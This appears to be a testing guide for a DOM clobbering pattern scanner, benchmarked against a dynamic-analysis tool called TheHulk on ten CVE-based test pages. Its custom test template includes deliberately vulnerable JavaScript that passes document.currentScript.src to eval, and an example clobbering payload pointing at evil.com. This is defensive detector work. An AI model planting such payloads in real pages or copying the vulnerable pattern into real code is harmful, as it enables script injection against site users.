# Testing Guide: DOM Clobbering Fast Scanner vs TheHulk

This guide explains how to test the accuracy of the Fast Scanner and compare it with TheHulk.

## Quick Start: Run Built-in Tests

```bash
# Run accuracy tests with verbose output
python test_accuracy.py -v

# Save results to JSON
python test_accuracy.py -v -o results.json
```

Expected output (10 test cases, 100% accuracy):
```
True Positives:   8
True Negatives:   2
False Positives:  0
False Negatives:  0
Accuracy:         100.0%
```

---

## Test Cases (Ground Truth)

The test suite includes 10 cases based on real CVEs and TheHulk paper findings:

| ID | Name | Vulnerable? | Pattern | CVE |
|----|------|-------------|---------|-----|
| 1 | Webpack currentScript | ✓ Yes | currentScript | CVE-2024-43788 |
| 2 | Google API scripts | ✓ Yes | scripts | Google API Client |
| 3 | MathJax window.X | ✓ Yes | windowUndefined | CVE-2024-43805 |
| 4 | Vite currentScript | ✓ Yes | currentScript | CVE-2024-45812 |
| 5 | Plotly PLOTLYENV | ✓ Yes | nested_lookup | - |
| 6 | Safe hardcoded | ✗ No | - | - |
| 7 | Safe validated | ✗ No | - | - |
| 8 | document.forms | ✓ Yes | namedCollections | - |
| 9 | Nested config | ✓ Yes | nested_lookup | - |
| 10 | getElementById+innerHTML | ✓ Yes | getbyid_innerhtml | - |

---

## Step-by-Step: Compare with TheHulk

### Step 1: Generate HTML Test Files

```bash
# Create test HTML files for TheHulk
python test_accuracy.py --create-hulk-tests ./hulk_test_pages
```

This creates:
```
hulk_test_pages/
├── manifest.json          # Ground truth metadata
├── webpack_currentscript.html
├── google_api_scripts.html
├── mathjax_config.html
├── vite_currentscript.html
├── plotly_env.html
├── safe_hardcoded.html
├── safe_validated.html
├── forms_collection.html
├── nested_config.html
└── innerhtml_sink.html
```

### Step 2: Serve Test Files

```bash
cd hulk_test_pages
python -m http.server 8080
```

### Step 3: Create URLs File

```bash
ls *.html | sed 's/^/http:\/\/localhost:8080\//' > urls.txt
```

### Step 4: Run TheHulk

```bash
cd /path/to/TheHulk

# Run gadget detection phase
node gadget-detection/browser/index.js \
    --urls ../hulk_test_pages/urls.txt \
    --output ../hulk_results/

# OR use the full pipeline
./gadget-detection/run.sh \
    --urls ../hulk_test_pages/urls.txt \
    --output ../hulk_results/
```

### Step 5: Compare Results

```bash
# Run Fast Scanner on same files
for f in hulk_test_pages/*.html; do
    echo "=== $f ===" 
    python fast_scanner.py --file "$f"
done > fast_scanner_results.txt

# Compare manually or write a diff script
```

---

## Understanding the Results

### Fast Scanner Output

```
[CRITICAL] COMBO: webpack_style at line 8
  Webpack-style gadget: currentScript.src to script loading (confidence: 95%)
  
[HIGH] namedCollections at line 3
  Named document collections can be clobbered -> Form action assignment
```

### TheHulk Output

TheHulk outputs JSON with taint traces:
```json
{
  "url": "http://localhost:8080/webpack_currentscript.html",
  "gadgets": [
    {
      "source": "document.currentScript",
      "sink": "script.src",
      "taint_trace": [...]
    }
  ]
}
```

### Comparison Criteria

| Metric | Fast Scanner | TheHulk |
|--------|-------------|---------|
| Detection method | Pattern matching | Dynamic taint tracking |
| Time per file | ~1ms | ~2-17 minutes |
| False positives | May have more | Very few (verified) |
| False negatives | May miss complex flows | Very few |
| Exploit generation | Template-based | Constraint solving |

---

## Adding Custom Test Cases

Edit `test_accuracy.py` and add to `GROUND_TRUTH_CASES`:

```python
{
    "id": "my_custom_test",
    "name": "My Custom Vulnerability",
    "vulnerable": True,  # or False for safe code
    "cve": "CVE-XXXX-XXXXX",  # optional
    "expected_pattern": "currentScript",  # pattern to match
    "code": """
// Your JavaScript code here
var x = document.currentScript.src;
eval(x);
    """,
    "exploit": '<img name="currentScript" src="https://evil.com" />'
}
```

---

## Testing on Real Websites

### Fast Scanner (seconds)
```bash
# Single URL
python tiered_scanner.py --url https://example.com

# Batch scan
echo "https://site1.com" > urls.txt
echo "https://site2.com" >> urls.txt
python tiered_scanner.py --urls urls.txt -o results.json
```

### TheHulk (minutes per site)
```bash
cd TheHulk
./gadget-detection/run.sh --url https://example.com --output results/
```

---

## Interpreting Risk Scores

| Score | Recommendation | Action |
|-------|----------------|--------|
| 0 | LIKELY_SAFE | Skip deep analysis |
| 1-4 | LOW_PRIORITY | Optional review |
| 5-14 | MANUAL_REVIEW | Human inspection |
| 15+ | DEEP_ANALYSIS_REQUIRED | Run TheHulk |

---

## Troubleshooting

### "No patterns found" but should detect

1. Check if the code is minified (pattern matching may fail)
2. Check variable aliasing (e.g., `var doc = document`)
3. Add custom patterns for the specific case

### High false positive rate

1. Lower the risk threshold
2. Add to safe patterns list
3. Implement context-aware filtering

### TheHulk comparison mismatch

1. TheHulk may find flows that pattern matching misses
2. Add the pattern to `HIGH_RISK_COMBINATIONS`
3. Consider the pattern a "false negative" for the fast scanner

---

## Sample Comparison Script

```python
#!/usr/bin/env python3
import json

def compare_results(fast_results, hulk_results, manifest):
    """Compare Fast Scanner vs TheHulk results"""
    
    with open(manifest) as f:
        ground_truth = {c['id']: c['vulnerable'] for c in json.load(f)}
    
    fast_detected = set()  # IDs detected by fast scanner
    hulk_detected = set()  # IDs detected by TheHulk
    
    # Parse results and populate sets...
    
    # Calculate agreement
    agreement = len(fast_detected & hulk_detected)
    fast_only = fast_detected - hulk_detected  # Potential FP
    hulk_only = hulk_detected - fast_detected  # Missed by fast
    
    print(f"Both detected: {agreement}")
    print(f"Fast only (potential FP): {fast_only}")
    print(f"Hulk only (FN for fast): {hulk_only}")
```
